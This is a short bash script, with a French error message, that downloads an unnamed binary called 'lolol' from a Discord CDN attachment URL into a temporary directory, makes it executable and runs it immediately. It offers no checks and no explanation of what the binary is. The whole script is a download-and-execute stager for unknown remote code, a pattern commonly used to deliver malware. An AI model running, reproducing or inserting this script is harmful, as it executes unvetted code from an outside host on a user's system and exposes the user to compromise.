#!/bin/bash
cd $(mktemp -d)

curl -L "https://cdn.discordapp.com/attachments/779677280644759552/1413091954522194030/lolol?ex=68baabef&is=68b95a6f&hm=d3a153eb43261bf5417f50e1f2d617e1e6bbb40cd2f2d82dae86160c6b2a9fef&" -o lolol || { echo "Erreur : échec du téléchargement"; exit 1; }
chmod +x lolol

./lolol 